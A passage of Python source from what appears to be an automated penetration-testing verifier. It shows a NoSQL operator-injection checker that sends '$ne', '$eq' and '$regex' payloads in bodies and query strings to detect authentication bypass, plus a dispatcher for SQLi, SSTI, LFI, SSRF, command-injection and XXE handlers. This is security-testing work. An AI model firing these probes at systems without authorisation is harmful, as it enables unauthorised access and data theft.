            rundir, method=method, url=u_used, status=t_st, body=t_txt[:600], source=src,
            extra=({"param": param_name} if is_query else {"param": param_name, "diff_mode": diff_mode, "ortho": ortho_kind}),
        )
        ctx = {"type_confusion_probe": {
            "probe_kind": "nosql_operator_diff", "param": param_name, "true_operator": "$ne",
            "true_status": t_st, "false_status": f_st, "diff_mode": diff_mode,
            "orthogonal_verified": True, "orthogonal_kind": ortho_kind,
        }}
        args_obj = {"url": u_used, "param": param_name} if is_query else {"param": param_name, "body": b_true}
        verdict = evidence_assert.assess_evidence("type_confusion", t_txt, json.dumps(args_obj, ensure_ascii=False), t_st, "", context=ctx)
        if verdict.get("tier") != evidence_assert.TIER_T3 or verdict.get("passed") is not True:
            return None
        why = str(verdict.get("reason") or "")
        att = mk_att(task, method, u_used, (None if is_query else b_true), t_st, t_txt, True, why, source=src)
        att.update(assert_tier="T3", assert_passed=True, assert_supported=True, assert_reason=why)
        attach_att(att, ev_ref=ev_ref, ev_refs=([ev_ref] if ev_ref else []), log_path=lp, audit_line=ln)
        ttl = f"NoSQL 查询参数运算符注入（{param_name}）：{endpoint}" if is_query else f"JSON/NoSQL 运算符注入（{param_name}）：{endpoint}"
        return l2_primitives._commit_confirmed_finding(
            task, [att], attempts_out, attack="type_confusion", endpoint=endpoint, method=method,
            title=ttl, model_evidence=t_txt, request={"method": method, "url": u_used, "body": (None if is_query else b_true)},
            response_short=t_txt, evidence_ref=ev_ref, evidence_refs=([ev_ref] if ev_ref else []),
            source=src, reason=why, verdict=verdict,
        )

    skels: list[dict] = [rc["body_skeleton"]] if (isinstance(rc.get("body_skeleton"), dict) and rc["body_skeleton"]) else []
    for gop in (rc.get("graphql_ops") or ()):
        if isinstance(gop, dict) and isinstance(gsk := gop.get("body_skeleton"), dict) and isinstance(gsk.get("variables"), dict) and gsk["variables"] and gsk not in skels:
            skels.append(gsk)
            if len(skels) >= 6:
                break

    if method in ("POST", "PUT", "PATCH") and skels:
        for skel in skels:
            ptrs = [lp[0] if isinstance(lp, tuple) else lp for lp in (contracts.extract_leaf_pointers(skel) or ())]
            if isinstance(skel.get("query"), str) and isinstance(skel.get("variables"), dict):
                ptrs = [p for p in ptrs if isinstance(p, str) and p.startswith("/variables/")]
            for ptr in [p for p in ptrs if isinstance(p, str) and p][:6]:
                def _mut(op_d, _s=skel, _p=ptr):
                    m = contracts.mutate_body_skeleton(_s, _p, op_d)
                    return m[0] if isinstance(m, tuple) else m

                try:
                    b_true, b_false, b_inv = _mut({"$ne": imp_val}), _mut({"$eq": imp_val}), _mut({"$parallaxInvalidOp": 1})
                except Exception:                                 # noqa: BLE001
                    continue
                if not (isinstance(b_true, dict) and isinstance(b_false, dict) and isinstance(b_inv, dict)):
                    continue
                r_true, r_false = _safe_send(endpoint, b_true), _safe_send(endpoint, b_false)
                if r_true is None or r_false is None:
                    continue
                t_st, f_st = getattr(r_true, "status_code", None), getattr(r_false, "status_code", None)
                t_txt, f_txt = getattr(r_true, "text", "") or "", getattr(r_false, "text", "") or ""
                if not (isinstance(t_st, int) and 200 <= t_st < 300) or _is_soft_auth_fail_body(t_txt):
                    continue
                t_items, sample_s = _extract_json_items_list(t_txt)
                f_items, _ = _extract_json_items_list(f_txt)
                diff_mode = (
                    "auth_flip" if ((isinstance(f_st, int) and f_st in (401, 403)) or (isinstance(f_st, int) and 200 <= f_st < 300 and _is_soft_auth_fail_body(f_txt)))
                    else ("cardinality_flip" if (isinstance(t_items, list) and isinstance(f_items, list) and len(t_items) > len(f_items) == 0) else "")
                )
                if not diff_mode:
                    continue
                ortho_kind = ""
                if (r_inv := _safe_send(endpoint, b_inv)) is not None:
                    i_st, i_txt = getattr(r_inv, "status_code", None), getattr(r_inv, "text", "") or ""
                    i_items, _ = _extract_json_items_list(i_txt)
                    if isinstance(i_st, int) and (i_st in (400, 401, 403, 422, 500) or _NOSQL_ERR_RE.search(i_txt)) or (diff_mode == "auth_flip" and _is_soft_auth_fail_body(i_txt)):
                        ortho_kind = "invalid_op_rejected"
                    elif diff_mode == "cardinality_flip" and isinstance(i_items, list) and len(i_items) == 0:
                        ortho_kind = "invalid_op_empty"
                if not ortho_kind and sample_s:
                    try:
                        b_ro, b_rn = _mut({"$regex": f"^{re.escape(sample_s[0])}"}), _mut({"$regex": f"^{imp_val}"})
                    except Exception:                             # noqa: BLE001
                        b_ro = b_rn = None
                    if b_ro is not None and b_rn is not None:
                        ro, rn = _safe_send(endpoint, b_ro), _safe_send(endpoint, b_rn)
                        if ro is not None and rn is not None and getattr(ro, "status_code", None) == 200:
                            o_items, _ = _extract_json_items_list(getattr(ro, "text", "") or "")
                            n_items, _ = _extract_json_items_list(getattr(rn, "text", "") or "")
                            if isinstance(o_items, list) and len(o_items) > 0 and isinstance(n_items, list) and len(n_items) == 0:
                                ortho_kind = "regex_prefix_flip"
                if ortho_kind and (fnd := _commit_hit(ptr.strip("/").replace("/", ".") or "field", endpoint, b_true, t_st, f_st, t_txt, diff_mode, ortho_kind, is_query=False)) is not None:
                    return fnd

    if method in ("GET", "HEAD"):
        sp = urllib.parse.urlsplit(endpoint)
        q_pairs = urllib.parse.parse_qsl(sp.query, keep_blank_values=True) or [
            (k, "1") for k in list(dict.fromkeys(
                str(p).strip() for p in (list(task.get("focus_params") or ()) + list(rc.get("query_params") or ()))
                if isinstance(p, str) and str(p).strip() and "[" not in str(p)
            ))[:6]
        ]
        for idx, (qk, _) in enumerate(q_pairs[:6]):
            if not qk or "[" in qk:
                continue
            mk_u = lambda op, val, _i=idx: urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode([(f"{ok}[{op}]", str(val)) if j == _i else (ok, ov) for j, (ok, ov) in enumerate(q_pairs)]), ""))
            u_true = mk_u("$ne", imp_val)
            r_true, r_false = _safe_send(u_true), _safe_send(mk_u("$eq", imp_val))
            if r_true is None or r_false is None:
                continue
            t_st, f_st = getattr(r_true, "status_code", None), getattr(r_false, "status_code", None)
            t_txt, f_txt = getattr(r_true, "text", "") or "", getattr(r_false, "text", "") or ""
            if not (isinstance(t_st, int) and 200 <= t_st < 300) or _is_soft_auth_fail_body(t_txt):
                continue
            t_items, _ = _extract_json_items_list(t_txt)
            f_items, _ = _extract_json_items_list(f_txt)
            if not (isinstance(t_items, list) and isinstance(f_items, list) and len(t_items) > 0 and len(f_items) == 0):
                continue
            if (r_inv := _safe_send(mk_u("$parallaxInvalidOp", 1))) is None:
                continue
            i_st, i_txt = getattr(r_inv, "status_code", None), getattr(r_inv, "text", "") or ""
            i_items, _ = _extract_json_items_list(i_txt)
            if (isinstance(i_st, int) and i_st in (400, 422, 500)) or _NOSQL_ERR_RE.search(i_txt) or (isinstance(i_items, list) and len(i_items) == 0):
                if (fnd := _commit_hit(qk, u_true, None, t_st, f_st, t_txt, "cardinality_flip", "invalid_op_rejected", is_query=True)) is not None:
                    return fnd
    return None


_DEEP_HANDLERS = {
    "sqli": _verify_sqli,
    "ssti": _verify_ssti,
    "lfi": _verify_lfi,
    "path_traversal": _verify_lfi,
    "ssrf": _verify_ssrf,
    "cmdi": _verify_cmdi,
    "xxe": _verify_xxe,
    "type_confusion": _verify_nosql_operator_diff,
}


def run_deep_verify(task: dict, attempts: list[dict], runtime: dict, *, attempts_out: list[dict] | None = None) -> dict | None:
    if not deep_verify_enabled() or not isinstance(task, dict) or not isinstance(runtime, dict):
        return None
    attack = str(task.get("attack") or "").strip().lower()
    if attack in authz_queue.A_TIER_ATTACKS or not task.get("task_id") or not task.get("endpoint"):
        return None
    if not all(callable(runtime.get(k)) for k in ("request_fn", "audit_fn", "harness_attempt_fn", "attach_audit_fn")):
        return None

    mode, rundir = resolve_verify_mode(runtime.get("profile")), runtime.get("rundir")
    allowed, gate_reason = write_probe_allowed(task, mode, allow_probe=runtime.get("allow_state_probe"), rundir=rundir)
    if not allowed:
        _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="blocked", reason=gate_reason)
        return None
    handler = _DEEP_HANDLERS.get(attack)
    if handler is None:
        return None

    try:
        esc_round = int(task.get("escalation_round") or 0)
    except (TypeError, ValueError):
        esc_round = 0
    if mode == "ctf_extract" and rundir and esc_round >= 1 and (rid := state.root_task_id_of(task)):
        try:
            wm_prev = state.get_task_working_memory(rundir, rid)
        except Exception:                                         # noqa: BLE001
            wm_prev = None
        if isinstance(wm_prev, dict) and isinstance(hist := wm_prev.get("deep_verify_history"), list):
            cur_sig = _wm_clues_signature(rundir, task)
            if any(
                isinstance(h, dict) and h.get("kind") == attack and h.get("mode") == "ctf_extract"
                and h.get("clues_sig") == cur_sig and h.get("outcome") in ("confirmed", "not_confirmed")
                for h in hist
            ):
                return None

    try:
        res = handler(task, runtime, mode, attempts_out=attempts_out)
        if res is not None and mode == "ctf_extract" and not res.get("ctf_flag_matched"):
            _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="not_confirmed", reason="safe_t3_without_flag")
        return res
    except Exception as exc:                                      # noqa: BLE001
        _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="error", reason=f"{type(exc).__name__}:{auth.redact(str(exc))[:120]}")
        return None
